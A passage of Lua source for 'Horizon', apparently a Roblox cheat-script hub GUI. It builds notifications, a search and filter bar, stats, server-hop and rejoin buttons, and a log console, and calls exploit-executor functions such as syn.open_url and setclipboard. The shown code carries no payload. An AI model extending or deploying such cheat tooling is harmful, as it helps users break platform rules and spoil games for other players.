NotificationLayout.VerticalAlignment = Enum.VerticalAlignment.Bottom
NotificationLayout.Padding = UDim.new(0, 15)
NotificationLayout.Parent = NotificationContainer

local function SendNotificationToast(message, notificationType)
	if ClientConfig.ShowNotifications == false then return end
	PlaySoundEffect(AUDIO_CLICK, 0.6)
	notificationType = notificationType or "info"
	
	local activeTheme = Themes[CurrentTheme] or Themes.DefaultDark
	local themeColor = (activeTheme.IsRainbow and RainbowColor) or activeTheme.Accent
	
	local typeIcons = {
		info = "i",
		success = "✓",
		warning = "!",
		error = "✕"
	}
	
	local typeTitles = {
		info = "System Notification",
		success = "Success",
		warning = "Warning",
		error = "Error Encountered"
	}
	
	local icon = typeIcons[notificationType] or typeIcons.info
	local titleText = typeTitles[notificationType] or typeTitles.info

	local Toast = Instance.new("Frame")
	Toast.Name = "Notification_" .. tick()
	Toast.Size = UDim2.new(0, 310, 0, 85)
	Toast.Position = UDim2.new(1, 400, 1, 0)
	Toast.BackgroundColor3 = Color3.fromRGB(15, 17, 20)
	Toast.BackgroundTransparency = 0.1
	Toast.BorderSizePixel = 0
	Toast.ZIndex = 100
	Toast.ClipsDescendants = true
	Toast.Parent = NotificationContainer
	Instance.new("UICorner", Toast).CornerRadius = UDim.new(0, 12)

	local ToastStroke = Instance.new("UIStroke")
	ToastStroke.Color = themeColor
	ToastStroke.Thickness = 1.2
	ToastStroke.Transparency = 0.4
	ToastStroke.Parent = Toast

	local IconBack = Instance.new("Frame")
	IconBack.Size = UDim2.new(0, 42, 0, 42)
	IconBack.Position = UDim2.new(0, 16, 0.5, -21)
	IconBack.BackgroundColor3 = themeColor
	IconBack.BackgroundTransparency = 0.85
	IconBack.ZIndex = 101
	IconBack.Parent = Toast
	Instance.new("UICorner", IconBack).CornerRadius = UDim.new(0, 14)

	local IconStroke = Instance.new("UIStroke")
	IconStroke.Color = themeColor
	IconStroke.Thickness = 1.5
	IconStroke.Transparency = 0.2
	IconStroke.Parent = IconBack

	local IconLabel = Instance.new("TextLabel")
	IconLabel.Size = UDim2.new(1, 0, 1, 0)
	IconLabel.Font = Enum.Font.GothamBlack
	IconLabel.TextSize = 20
	IconLabel.TextColor3 = themeColor
	IconLabel.Text = icon
	IconLabel.BackgroundTransparency = 1
	IconLabel.ZIndex = 102
	IconLabel.Parent = IconBack

	local Title = Instance.new("TextLabel")
	Title.Text = string.upper(titleText)
	Title.Size = UDim2.new(1, -85, 0, 20)
	Title.Position = UDim2.new(0, 72, 0, 14)
	Title.Font = Enum.Font.GothamBold
	Title.TextSize = 12
	Title.TextColor3 = Color3.fromRGB(255, 255, 255)
	Title.BackgroundTransparency = 1
	Title.TextXAlignment = Enum.TextXAlignment.Left
	Title.ZIndex = 101
	Title.Parent = Toast

	local MsgLabel = Instance.new("TextLabel")
	MsgLabel.Size = UDim2.new(1, -85, 0, 36)
	MsgLabel.Position = UDim2.new(0, 72, 0, 36)
	MsgLabel.Font = Enum.Font.GothamMedium
	MsgLabel.TextSize = 11
	MsgLabel.TextColor3 = Color3.fromRGB(190, 195, 200)
	MsgLabel.TextWrapped = true
	MsgLabel.TextXAlignment = Enum.TextXAlignment.Left
	MsgLabel.TextYAlignment = Enum.TextYAlignment.Top
	MsgLabel.BackgroundTransparency = 1
	MsgLabel.ZIndex = 101
	MsgLabel.Text = message
	MsgLabel.Parent = Toast

	local ProgressBar = Instance.new("Frame")
	ProgressBar.Size = UDim2.new(1, 0, 0, 3)
	ProgressBar.Position = UDim2.new(0, 0, 1, -3)
	ProgressBar.BackgroundColor3 = themeColor
	ProgressBar.BorderSizePixel = 0
	ProgressBar.ZIndex = 102
	ProgressBar.Parent = Toast
	Instance.new("UICorner", ProgressBar).CornerRadius = UDim.new(0, 3)

	TweenService:Create(Toast, TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
		Position = UDim2.new(1, -320, 1, 0)
	}):Play()

	TweenService:Create(ProgressBar, TweenInfo.new(4.5, Enum.EasingStyle.Linear, Enum.EasingDirection.In), {
		Size = UDim2.new(0, 0, 0, 3)
	}):Play()

	task.delay(4.5, function()
		if not Toast or not Toast.Parent then return end
		local exitTween = TweenService:Create(Toast, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.In), {
			Position = UDim2.new(1, 400, 1, 0)
		})
		exitTween:Play()
		exitTween.Completed:Connect(function()
			if Toast and Toast.Parent then Toast:Destroy() end
		end)
	end)
end

local TopBar = Instance.new("Frame")
TopBar.Name = "TopBar"
TopBar.Size = UDim2.new(1, 0, 0, 65)
TopBar.BackgroundTransparency = 1
TopBar.ZIndex = 2
TopBar.Parent = FrameContainer

local TitleLabel = Instance.new("TextLabel")
TitleLabel.Name = "HubTitle"
TitleLabel.Text = "Horizon"
TitleLabel.Size = UDim2.new(0, 120, 1, 0)
TitleLabel.Position = UDim2.new(0, 24, 0, 0)
TitleLabel.Font = Enum.Font.GothamBold
TitleLabel.TextSize = 24
TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
TitleLabel.BackgroundTransparency = 1
TitleLabel.Parent = TopBar

local SearchBox = Instance.new("TextBox")
SearchBox.Name = "SearchBox"
SearchBox.PlaceholderText = "Search..."
SearchBox.Text = ""
SearchBox.Size = UDim2.new(0, 170, 0, 36)
SearchBox.Position = UDim2.new(0, 130, 0.5, -18)
SearchBox.Font = Enum.Font.GothamSemibold
SearchBox.TextSize = 13
SearchBox.TextColor3 = Color3.fromRGB(240, 240, 240)
SearchBox.PlaceholderColor3 = Color3.fromRGB(80, 80, 80)
SearchBox.BackgroundColor3 = Color3.fromRGB(20, 22, 21)
SearchBox.TextXAlignment = Enum.TextXAlignment.Left
SearchBox.Parent = TopBar

local SearchPadding = Instance.new("UIPadding")
SearchPadding.PaddingLeft = UDim.new(0, 14)
SearchPadding.Parent = SearchBox
Instance.new("UICorner", SearchBox).CornerRadius = UDim.new(0, 10)

local FilterSelector = Instance.new("TextButton")
FilterSelector.Name = "FilterSelector"
FilterSelector.Size = UDim2.new(0, 130, 0, 36)
FilterSelector.Position = UDim2.new(0, 310, 0.5, -18)
FilterSelector.Font = Enum.Font.GothamSemibold
FilterSelector.TextSize = 12
FilterSelector.Text = "Filter: All"
FilterSelector.TextColor3 = Color3.fromRGB(240, 240, 240)
FilterSelector.BackgroundColor3 = Color3.fromRGB(20, 22, 21)
FilterSelector.ZIndex = 30
FilterSelector.Parent = TopBar
Instance.new("UICorner", FilterSelector).CornerRadius = UDim.new(0, 10)
ApplyHoverAnimation(FilterSelector, {BackgroundColor3 = Color3.fromRGB(28, 31, 30)}, {BackgroundColor3 = Color3.fromRGB(20, 22, 21)})

local FilterArrow = Instance.new("TextLabel")
FilterArrow.Size = UDim2.new(0, 25, 1, 0)
FilterArrow.Position = UDim2.new(1, -25, 0, 0)
FilterArrow.Font = Enum.Font.GothamBold
FilterArrow.TextSize = 10
FilterArrow.Text = "▼"
FilterArrow.TextColor3 = Color3.fromRGB(140, 145, 140)
FilterArrow.BackgroundTransparency = 1
FilterArrow.ZIndex = 31
FilterArrow.Parent = FilterSelector

local FilterContainer = Instance.new("Frame")
FilterContainer.Name = "FilterContainer"
FilterContainer.Size = UDim2.new(1, 0, 0, 0)
FilterContainer.Position = UDim2.new(0, 0, 1, 4)
FilterContainer.BackgroundColor3 = Color3.fromRGB(24, 26, 25)
FilterContainer.BorderSizePixel = 0
FilterContainer.ClipsDescendants = true
FilterContainer.ZIndex = 32
FilterContainer.Visible = false
FilterContainer.Parent = FilterSelector
Instance.new("UICorner", FilterContainer).CornerRadius = UDim.new(0, 8)

local FilterListLayout = Instance.new("UIListLayout")
FilterListLayout.Padding = UDim.new(0, 2)
FilterListLayout.Parent = FilterContainer

local FilterOptions = {"All", "Free", "Paid", "Key System", "No Key", "A-Z", "Z-A"}
local function RenderScriptsViewEngine(searchFilter) end
local function ApplyColorThemeScheme() end

for _, optionName in ipairs(FilterOptions) do
	local OBtn = Instance.new("TextButton")
	OBtn.Name = optionName
	OBtn.Text = "  " .. optionName
	OBtn.Size = UDim2.new(1, 0, 0, 28)
	OBtn.Font = Enum.Font.GothamSemibold
	OBtn.TextSize = 11
	OBtn.TextColor3 = Color3.fromRGB(220, 220, 220)
	OBtn.BackgroundTransparency = 1
	OBtn.TextXAlignment = Enum.TextXAlignment.Left
	OBtn.ZIndex = 33
	OBtn.Parent = FilterContainer

	ApplyHoverAnimation(OBtn, {BackgroundTransparency = 0.9, TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundTransparency = 1, TextColor3 = Color3.fromRGB(220, 220, 220)})

	OBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		CurrentFilterType = optionName
		FilterSelector.Text = "Filter: " .. optionName
		FilterDropdownExpanded = false
		FilterArrow.Text = "▼"
		TweenService:Create(FilterContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
		task.delay(0.25, function() FilterContainer.Visible = false end)
		RenderScriptsViewEngine(SearchBox.Text)
	end)
end

FilterSelector.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	FilterDropdownExpanded = not FilterDropdownExpanded
	FilterArrow.Text = FilterDropdownExpanded and "▲" or "▼"
	if FilterDropdownExpanded then
		FilterContainer.Visible = true
		TweenService:Create(FilterContainer, TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(1, 0, 0, #FilterOptions * 30)}):Play()
	else
		TweenService:Create(FilterContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quart, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 0, 0)}):Play()
		task.delay(0.25, function() FilterContainer.Visible = false end)
	end
end)

local StatsFrame = Instance.new("Frame")
StatsFrame.Name = "StatsFrame"
StatsFrame.Size = UDim2.new(0, 140, 0, 30)
StatsFrame.Position = UDim2.new(1, -260, 0.5, -15)
StatsFrame.BackgroundTransparency = 1
StatsFrame.Visible = ClientConfig.ShowStats
StatsFrame.Parent = TopBar

local StatsLayout = Instance.new("UIListLayout")
StatsLayout.FillDirection = Enum.FillDirection.Horizontal
StatsLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
StatsLayout.VerticalAlignment = Enum.VerticalAlignment.Center
StatsLayout.Padding = UDim.new(0, 12)
StatsLayout.Parent = StatsFrame

local FpsDisplay = Instance.new("TextLabel")
FpsDisplay.Font = Enum.Font.GothamBold
FpsDisplay.TextSize = 11
FpsDisplay.TextXAlignment = Enum.TextXAlignment.Right
FpsDisplay.BackgroundTransparency = 1
FpsDisplay.Size = UDim2.new(0, 55, 1, 0)
FpsDisplay.Parent = StatsFrame

local PingDisplay = Instance.new("TextLabel")
PingDisplay.Font = Enum.Font.GothamBold
PingDisplay.TextSize = 11
PingDisplay.TextXAlignment = Enum.TextXAlignment.Right
PingDisplay.BackgroundTransparency = 1
PingDisplay.Size = UDim2.new(0, 60, 1, 0)
PingDisplay.Parent = StatsFrame

local ServerControlsFrame = Instance.new("Frame")
ServerControlsFrame.Name = "ServerControlsFrame"
ServerControlsFrame.Size = UDim2.new(0, 140, 0, 30)
ServerControlsFrame.Position = UDim2.new(1, -380, 0.5, -15)
ServerControlsFrame.BackgroundTransparency = 1
ServerControlsFrame.Visible = ClientConfig.ShowServerControls
ServerControlsFrame.Parent = TopBar

local ServerControlsLayout = Instance.new("UIListLayout")
ServerControlsLayout.FillDirection = Enum.FillDirection.Horizontal
ServerControlsLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
ServerControlsLayout.VerticalAlignment = Enum.VerticalAlignment.Center
ServerControlsLayout.Padding = UDim.new(0, 8)
ServerControlsLayout.Parent = ServerControlsFrame

local TopRejoinBtn = Instance.new("TextButton")
TopRejoinBtn.Size = UDim2.new(0, 65, 0, 24)
TopRejoinBtn.Text = "REJOIN"
TopRejoinBtn.Font = Enum.Font.GothamBold
TopRejoinBtn.TextSize = 10
TopRejoinBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
TopRejoinBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
TopRejoinBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopRejoinBtn).CornerRadius = UDim.new(0, 6)
ApplyHoverAnimation(TopRejoinBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36), TextColor3 = Color3.fromRGB(200, 200, 200)})

local TopHopBtn = Instance.new("TextButton")
TopHopBtn.Size = UDim2.new(0, 50, 0, 24)
TopHopBtn.Text = "HOP"
TopHopBtn.Font = Enum.Font.GothamBold
TopHopBtn.TextSize = 10
TopHopBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
TopHopBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
TopHopBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopHopBtn).CornerRadius = UDim.new(0, 6)

local TopDiscordBtn = Instance.new("TextButton")
TopDiscordBtn.Size = UDim2.new(0, 58, 0, 24)
TopDiscordBtn.Text = "DISCORD"
TopDiscordBtn.Font = Enum.Font.GothamBold
TopDiscordBtn.TextSize = 9
TopDiscordBtn.BackgroundColor3 = Color3.fromRGB(88, 101, 242)
TopDiscordBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
TopDiscordBtn.Parent = ServerControlsFrame
Instance.new("UICorner", TopDiscordBtn).CornerRadius = UDim.new(0, 6)
TopDiscordBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	CopyDiscordInvite()
end)
ApplyHoverAnimation(TopHopBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36), TextColor3 = Color3.fromRGB(200, 200, 200)})

TopRejoinBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	TopRejoinBtn.Text = "..."
	local TeleportService = game:GetService("TeleportService")
	TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
end)

TopHopBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	if TopHopBtn:GetAttribute("Busy") then return end
	TopHopBtn:SetAttribute("Busy", true)
	TopHopBtn.Text = "..."
	task.spawn(function()
		local success, result = pcall(function()
			local url = "https://games.roblox.com/v1/games/" .. game.PlaceId .. "/servers/Public?sortOrder=Asc&limit=25"
			local response = game:HttpGet(url)
			local data = HttpService:JSONDecode(response)
			if data and data.data then
				for _, server in ipairs(data.data) do
					if server.playing < server.maxPlayers and server.id ~= game.JobId then
						game:GetService("TeleportService"):TeleportToPlaceInstance(game.PlaceId, server.id, LocalPlayer)
						return true
					end
				end
			end
			return false
		end)
		
		if not success or result == false then
			TopHopBtn.Text = "FAIL"
			SendNotificationToast("Server hop failed (slow wifi or no servers)", "error")
			task.wait(2)
		end
		if TopHopBtn and TopHopBtn.Parent then
			TopHopBtn.Text = "HOP"
			TopHopBtn:SetAttribute("Busy", false)
		end
	end)
end)

task.spawn(function()
	local lastUpdate = os.clock()
	local frames = 0
	RunService.RenderStepped:Connect(function()
		frames = frames + 1
	end)
	while true do
		task.wait(1)
		local activeTheme = Themes[CurrentTheme]
		local textCol = activeTheme and activeTheme.Text or Color3.fromRGB(245, 245, 245)
		FpsDisplay.TextColor3 = textCol
		PingDisplay.TextColor3 = textCol
		FpsDisplay.Text = "FPS: " .. tostring(frames)
		frames = 0
		local ping = 0
		pcall(function() ping = math.floor(LocalPlayer:GetNetworkPing() * 1000) end)
		if ping <= 0 then
			pcall(function()
				local pingString = Stats.Network.ServerStatsItem["Data Ping"]:GetValueString()
				local pingNum = string.match(pingString, "%d+")
				if pingNum then ping = tonumber(pingNum) end
			end)
		end
		PingDisplay.Text = "PING: " .. tostring(ping) .. "ms"
	end
end)

local WindowControls = Instance.new("Frame")
WindowControls.Name = "WindowControls"
WindowControls.Size = UDim2.new(0, 80, 0, 30)
WindowControls.Position = UDim2.new(1, -104, 0.5, -15)
WindowControls.BackgroundTransparency = 1
WindowControls.Parent = TopBar

local MinimizeButton = Instance.new("TextButton")
MinimizeButton.Name = "MinBtn"
MinimizeButton.Text = "—"
MinimizeButton.Size = UDim2.new(0, 30, 0, 30)
MinimizeButton.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
MinimizeButton.TextColor3 = Color3.fromRGB(200, 200, 200)
MinimizeButton.Font = Enum.Font.GothamBold
MinimizeButton.TextSize = 12
MinimizeButton.Parent = WindowControls
Instance.new("UICorner", MinimizeButton).CornerRadius = UDim.new(0, 8)
ApplyHoverAnimation(MinimizeButton, {BackgroundColor3 = Color3.fromRGB(45, 45, 45), TextColor3 = Color3.fromRGB(255, 255, 255)}, {BackgroundColor3 = Color3.fromRGB(35, 35, 35), TextColor3 = Color3.fromRGB(200, 200, 200)})

local CloseButton = Instance.new("TextButton")
CloseButton.Name = "CloseBtn"
CloseButton.Text = "X"
CloseButton.Size = UDim2.new(0, 30, 0, 30)
CloseButton.Position = UDim2.new(1, -30, 0, 0)
CloseButton.BackgroundColor3 = Color3.fromRGB(192, 57, 43)
CloseButton.TextColor3 = Color3.fromRGB(255, 255, 255)
CloseButton.Font = Enum.Font.GothamBold
CloseButton.TextSize = 11
CloseButton.Parent = WindowControls
Instance.new("UICorner", CloseButton).CornerRadius = UDim.new(0, 8)
ApplyHoverAnimation(CloseButton, {BackgroundColor3 = Color3.fromRGB(231, 76, 60)}, {BackgroundColor3 = Color3.fromRGB(192, 57, 43)})

local Sidebar = Instance.new("Frame")
Sidebar.Name = "Sidebar"
Sidebar.Size = UDim2.new(0, 215, 1, -65)
Sidebar.Position = UDim2.new(0, 0, 0, 65)
Sidebar.BorderSizePixel = 0
Sidebar.Parent = FrameContainer

local SidebarCorner = Instance.new("UICorner")
SidebarCorner.CornerRadius = UDim.new(0, 14) 
SidebarCorner.Parent = Sidebar

Sidebar.ClipsDescendants = true

local SidebarLayout = Instance.new("UIListLayout")
SidebarLayout.Padding = UDim.new(0, 3)
SidebarLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
SidebarLayout.SortOrder = Enum.SortOrder.LayoutOrder
SidebarLayout.Parent = Sidebar

local SidebarPadding = Instance.new("UIPadding")
SidebarPadding.PaddingTop = UDim.new(0, 10)
SidebarPadding.PaddingLeft = UDim.new(0, 12)
SidebarPadding.PaddingRight = UDim.new(0, 12)
SidebarPadding.Parent = Sidebar

local Categories = {"Home", "Universal", "Games", "Visuals", "Legit", "Favorites", "Executor", "Servers", "Updates", "Feedback", "Settings"}
local HUB_VERSION = "v2.6.0"
local ExecutorTabs = {{Name = "Tab 1", Code = ""}}
local CurrentExecutorTab = 1
local PendingFeedbackPrefill = nil
local PendingFeedbackType = nil
for i, catName in ipairs(Categories) do
	local CatBtn = Instance.new("TextButton")
	CatBtn.Name = catName
	CatBtn.Text = "  " .. catName
	CatBtn.Size = UDim2.new(1, 0, 0, 36)
	CatBtn.Font = Enum.Font.GothamSemibold
	CatBtn.TextSize = 13
	CatBtn.TextColor3 = Color3.fromRGB(140, 145, 140)
	CatBtn.BackgroundTransparency = 1
	CatBtn.BackgroundColor3 = Color3.fromRGB(22, 24, 25)
	CatBtn.TextXAlignment = Enum.TextXAlignment.Left
	CatBtn.LayoutOrder = i
	CatBtn.Parent = Sidebar
	Instance.new("UICorner", CatBtn).CornerRadius = UDim.new(0, 8)

	local SelectionBar = Instance.new("Frame")
	SelectionBar.Name = "SelectionBar"
	SelectionBar.Size = UDim2.new(0, 4, 0, 18)
	SelectionBar.Position = UDim2.new(0, 0, 0.5, -9)
	SelectionBar.BackgroundColor3 = Color3.fromRGB(46, 204, 113)
	SelectionBar.BorderSizePixel = 0
	SelectionBar.Visible = (catName == "Home")
	SelectionBar.Parent = CatBtn
	Instance.new("UICorner", SelectionBar).CornerRadius = UDim.new(0, 2)

	CatBtn.MouseButton1Click:Connect(function()
		PlaySoundEffect(AUDIO_CLICK, 0.4)
		CurrentCategory = catName
		ApplyColorThemeScheme()
		RenderScriptsViewEngine(SearchBox.Text)
	end)

	ApplyHoverAnimation(CatBtn, {BackgroundTransparency = 0.7}, {BackgroundTransparency = 1})
end

local ContentContainer = Instance.new("ScrollingFrame")
ContentContainer.Name = "ContentContainer"
ContentContainer.Size = UDim2.new(1, -235, 1, -215)
ContentContainer.Position = UDim2.new(0, 225, 0, 75)
ContentContainer.BackgroundTransparency = 1
ContentContainer.BorderSizePixel = 0
ContentContainer.ScrollBarThickness = IsMobileDevice and 8 or 4
ContentContainer.ScrollingDirection = Enum.ScrollingDirection.Y
ContentContainer.ElasticBehavior = Enum.ElasticBehavior.Always
ContentContainer.ScrollBarImageColor3 = Color3.fromRGB(45, 45, 45)
ContentContainer.Parent = FrameContainer

local GridLayout = Instance.new("UIGridLayout")
if IsMobileDevice then
	GridLayout.CellSize = UDim2.new(0, 240, 0, 200)
	GridLayout.CellPadding = UDim2.new(0, 10, 0, 10)
else
	GridLayout.CellSize = UDim2.new(0, 275, 0, 210)
	GridLayout.CellPadding = UDim2.new(0, 16, 0, 16)
end
GridLayout.Parent = ContentContainer

local EmptyNoticeLabel = Instance.new("TextLabel")
EmptyNoticeLabel.Name = "EmptyNotice"
EmptyNoticeLabel.Text = "No scripts found."
EmptyNoticeLabel.Size = UDim2.new(1, -20, 0, 40)
EmptyNoticeLabel.Position = UDim2.new(0, 0, 0, 40)
EmptyNoticeLabel.Font = Enum.Font.GothamSemibold
EmptyNoticeLabel.TextSize = 30
EmptyNoticeLabel.BackgroundTransparency = 1
EmptyNoticeLabel.Visible = false
EmptyNoticeLabel.Parent = ContentContainer

local ConsoleFrame = Instance.new("Frame")
ConsoleFrame.Name = "ConsoleFrame"
ConsoleFrame.Size = UDim2.new(1, -235, 0, 115)
ConsoleFrame.Position = UDim2.new(0, 225, 1, -130)
ConsoleFrame.BorderSizePixel = 0
ConsoleFrame.Parent = FrameContainer
Instance.new("UICorner", ConsoleFrame).CornerRadius = UDim.new(0, 10)

local ConsoleHeader = Instance.new("TextLabel")
ConsoleHeader.Text = "  LOGS"
ConsoleHeader.Size = UDim2.new(1, 0, 0, 24)
ConsoleHeader.Font = Enum.Font.GothamBold
ConsoleHeader.TextSize = 10
ConsoleHeader.TextColor3 = Color3.fromRGB(90, 95, 91)
ConsoleHeader.TextXAlignment = Enum.TextXAlignment.Left
ConsoleHeader.Parent = ConsoleFrame
Instance.new("UICorner", ConsoleHeader).CornerRadius = UDim.new(0, 10)

local CopyConsoleBtn = Instance.new("TextButton")
CopyConsoleBtn.Text = "Copy Logs"
CopyConsoleBtn.Size = UDim2.new(0, 80, 0, 18)
CopyConsoleBtn.Position = UDim2.new(1, -175, 0, 3)
CopyConsoleBtn.Font = Enum.Font.GothamBold
CopyConsoleBtn.TextSize = 10
CopyConsoleBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
CopyConsoleBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
CopyConsoleBtn.Parent = ConsoleHeader
Instance.new("UICorner", CopyConsoleBtn).CornerRadius = UDim.new(0, 4)
ApplyHoverAnimation(CopyConsoleBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36)})

local ClearConsoleBtn = Instance.new("TextButton")
ClearConsoleBtn.Text = "Clear Logs"
ClearConsoleBtn.Size = UDim2.new(0, 80, 0, 18)
ClearConsoleBtn.Position = UDim2.new(1, -90, 0, 3)
ClearConsoleBtn.Font = Enum.Font.GothamBold
ClearConsoleBtn.TextSize = 10
ClearConsoleBtn.TextColor3 = Color3.fromRGB(200, 200, 200)
ClearConsoleBtn.BackgroundColor3 = Color3.fromRGB(35, 38, 36)
ClearConsoleBtn.Parent = ConsoleHeader
Instance.new("UICorner", ClearConsoleBtn).CornerRadius = UDim.new(0, 4)
ApplyHoverAnimation(ClearConsoleBtn, {BackgroundColor3 = Color3.fromRGB(45, 48, 46)}, {BackgroundColor3 = Color3.fromRGB(35, 38, 36)})

local ConsoleScroll = Instance.new("ScrollingFrame")
ConsoleScroll.Size = UDim2.new(1, -16, 1, -32)
ConsoleScroll.Position = UDim2.new(0, 8, 0, 28)
ConsoleScroll.BackgroundTransparency = 1
ConsoleScroll.BorderSizePixel = 0
ConsoleScroll.ScrollBarThickness = 3
ConsoleScroll.ScrollBarImageColor3 = Color3.fromRGB(50, 50, 50)
ConsoleScroll.Parent = ConsoleFrame

local ConsoleLayout = Instance.new("UIListLayout")
ConsoleLayout.Padding = UDim.new(0, 4)
ConsoleLayout.SortOrder = Enum.SortOrder.LayoutOrder
ConsoleLayout.Parent = ConsoleScroll

function CopyDiscordInvite()
	local opened = false
	-- Try open in browser (executor / platform dependent)
	pcall(function()
		local GuiService = game:GetService("GuiService")
		if GuiService.OpenBrowserWindow then
			GuiService:OpenBrowserWindow(DISCORD_INVITE)
			opened = true
		end
	end)
	if not opened then
		pcall(function()
			if openbrowser then openbrowser(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if open_browser then open_browser(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if syn and syn.open_url then syn.open_url(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if fluxus and fluxus.open_url then fluxus.open_url(DISCORD_INVITE) opened = true end
		end)
	end
	if not opened then
		pcall(function()
			if request then
				-- some mobile executors
				if setclipboard then setclipboard(DISCORD_INVITE) end
			end
		end)
	end

	if opened then
		pcall(function()
			SendNotificationToast("Opening Discord invite...", "success")
		end)
		return
	end

	-- Fallback: copy link
	local copied = false
	if setclipboard then
		copied = pcall(setclipboard, DISCORD_INVITE)
	end
	if not copied then
		pcall(function()
			if toclipboard then toclipboard(DISCORD_INVITE) copied = true end
		end)
	end
	pcall(function()
		if copied then
			SendNotificationToast("Couldn't open browser — Discord link copied!", "info")
		else
			SendNotificationToast("Discord: " .. DISCORD_INVITE, "info")
		end
	end)
end

local function LogToConsole(message, messageType)
	local msgStr = tostring(message or "")
	-- Dedupe: if the same message body already exists, keep only one and bump count
	for _, child in ipairs(ConsoleScroll:GetChildren()) do
		if child:IsA("TextLabel") and child:GetAttribute("RawMsg") == msgStr then
			local count = (child:GetAttribute("RepeatCount") or 1) + 1
			child:SetAttribute("RepeatCount", count)
			local timestamp = os.date("%H:%M:%S")
			if count > 1 then
				child.Text = string.format("[%s] %s  (x%d)", timestamp, msgStr, count)
			else
				child.Text = string.format("[%s] %s", timestamp, msgStr)
			end
			return
		end
	end

	local existingLogs = {}
	for _, child in ipairs(ConsoleScroll:GetChildren()) do
		if child:IsA("TextLabel") then table.insert(existingLogs, child) end
	end

	if #existingLogs >= 50 then
		table.sort(existingLogs, function(a, b) return a.LayoutOrder < b.LayoutOrder end)
		while #existingLogs >= 50 do
			local oldLog = table.remove(existingLogs, 1)
			if oldLog then oldLog:Destroy() end
		end
	end

	local LogLabel = Instance.new("TextLabel")
	LogLabel.Size = UDim2.new(1, 0, 0, 0)
	LogLabel.Font = Enum.Font.Code
	LogLabel.TextSize = 11
	LogLabel.TextXAlignment = Enum.TextXAlignment.Left
	LogLabel.BackgroundTransparency = 1
	LogLabel.TextWrapped = true
	LogLabel.LayoutOrder = os.time() + math.random(1, 1000)
	LogLabel.TextTransparency = 1
	LogLabel:SetAttribute("RawMsg", msgStr)
	LogLabel:SetAttribute("RepeatCount", 1)

	local timestamp = os.date("%H:%M:%S")
	LogLabel.Text = string.format("[%s] %s", timestamp, msgStr)

	if messageType == Enum.MessageType.MessageError then
		LogLabel.TextColor3 = Color3.fromRGB(231, 76, 60)
	elseif messageType == Enum.MessageType.MessageWarning then
		LogLabel.TextColor3 = Color3.fromRGB(241, 196, 15)
	else
		LogLabel.TextColor3 = Color3.fromRGB(180, 185, 180)
	end

	LogLabel.Parent = ConsoleScroll
	TweenService:Create(LogLabel, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Size = UDim2.new(1, 0, 0, 16), TextTransparency = 0}):Play()
	ConsoleScroll.CanvasSize = UDim2.new(0, 0, 0, ConsoleLayout.AbsoluteContentSize.Y + 16)
	ConsoleScroll.CanvasPosition = Vector2.new(0, ConsoleScroll.CanvasSize.Y.Offset)
end

LogService.MessageOut:Connect(LogToConsole)

ClearConsoleBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	for _, logObj in ipairs(ConsoleScroll:GetChildren()) do
		if logObj:IsA("TextLabel") then logObj:Destroy() end
	end
	ConsoleScroll.CanvasSize = UDim2.new(0, 0, 0, 0)
end)

CopyConsoleBtn.MouseButton1Click:Connect(function()
	PlaySoundEffect(AUDIO_CLICK, 0.4)
	local compiledText = ""
	for _, logObj in ipairs(ConsoleScroll:GetChildren()) do
		if logObj:IsA("TextLabel") then compiledText = compiledText .. logObj.Text .. "\n" end
	end
	if setclipboard then
		setclipboard(compiledText)
		SendNotificationToast("Logs copied to clipboard.", "success")
	else
		SendNotificationToast("Clipboard operations not supported.", "error")
	end
end)

local function ClearViewportFrameElements()
	for _, child in ipairs(ContentContainer:GetChildren()) do
		if not child:IsA("UIGridLayout") and child.Name ~= "EmptyNotice" then child:Destroy() end
	end
end

ApplyColorThemeScheme = function()
	local activeConfig = Themes[CurrentTheme]
	if not activeConfig then return end

	FrameContainer.BackgroundColor3 = activeConfig.Background
	FrameContainer.BackgroundTransparency = 0
	ConsoleFrame.BackgroundColor3 = activeConfig.Background
	ConsoleFrame.BackgroundTransparency = 0
